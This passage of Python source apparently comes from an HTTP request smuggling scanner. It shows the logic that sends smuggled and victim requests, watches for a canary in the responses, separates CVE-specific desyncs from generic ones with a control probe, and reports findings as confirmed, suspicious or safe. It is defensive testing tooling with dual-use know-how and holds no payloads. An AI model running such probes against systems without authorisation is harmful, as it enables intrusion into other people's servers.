        PATIENTLY, because a held desync delivers the smuggled reply late (see
        _drain_until). We stop the instant the canary shows up."""
        stalled = False
        statuses: list = []
        err = None

        def _hit(outs):
            raw = b"".join(x.raw for x in outs)
            return canary in raw and canary not in clean_raw

        for _ in range(attempts):
            try:
                with Connection(target, timeout=cfg.hang_timeout,
                                verify=cfg.verify) as c:
                    c.send(prim)
                    if send_victim:
                        time.sleep(0.3)
                        c.send(victim)
                    resps = _drain_until(c, reads + 2, drain_to, patient, _hit)
            except Exception as e:  # noqa: BLE001
                err = str(e)
                continue
            statuses = [r.status for r in resps]
            if _hit(resps):
                return True, statuses, stalled, err
            got_real = any(r.status is not None for r in resps)
            if not got_real:
                # nothing came back AT ALL within the patient budget: a genuine
                # stall (the back-end is holding and never delivered). Worth a retry
                # - the hold/pipelining race is timing-flaky.
                stalled = True
            else:
                # the target DID respond (just not with the canary): it is not this
                # bug - retrying cannot make a canary appear, so stop wasting attempts.
                break
        return False, statuses, stalled, err

    reflected, last_statuses, stalled_any, last_err = _reflects(primary)
    if reflected:
        # Discriminate the CVE's specific mechanism from a generic desync: if the
        # control (same smuggle WITHOUT the CVE trigger) ALSO reflects the canary,
        # the target just desyncs generically - do not attribute THIS CVE.
        if control_primary is not None:
            ctrl_reflected, _, _, _ = _reflects(control_primary)
            if ctrl_reflected:
                return Finding(
                    title, cls, "safe", "n/a",
                    detail="canary reflected with AND without the CVE-specific "
                           "trigger - a generic desync of this stack, not this "
                           "CVE's mechanism (not attributed)",
                    evidence={"statuses": last_statuses})
        return Finding(title, cls, "vuln", "confirmed",
                       detail="smuggled request was processed (canary reflected "
                              "in the response stream)",
                       evidence={"statuses": last_statuses}, needs_sticky=True,
                       exploited=True)   # a confirmed CVE PoC = demonstrated impact

    if last_err and not last_statuses:
        return Finding(title, cls, "error", "n/a",
                       detail=f"sticky send failed: {last_err}", needs_sticky=True)
    if stalled_any:
        return Finding(title, cls, "suspicious", "possible",
                       detail=f"response stream stalled after the smuggled request "
                              f"across {attempts} attempt(s) (possible desync; "
                              f"verify manually)",
                       evidence={"statuses": last_statuses}, needs_sticky=True)
    return Finding(title, cls, "safe", "n/a",
                   detail=f"no canary reflection / no stall in {attempts} attempt(s)",
                   evidence={"statuses": last_statuses})


def run_bytes(target: Target, ctx: BuildCtx, primary: bytes, cfg: OracleConfig,
              baseline: float, *, kind: str = "differential",
              victim: bytes | None = None, title: str = "custom probe",
              cls: str = "CVE", needs_sticky: bool = True) -> Finding:
    """Convenience wrapper so CVE plugins can reuse the oracle with raw bytes."""
    probe = Probe(name=title, cls=cls, level=3, kind=kind, primary=primary,
                  victim=victim, needs_sticky=needs_sticky)
    return run_probe(target, ctx, probe, cfg, baseline)
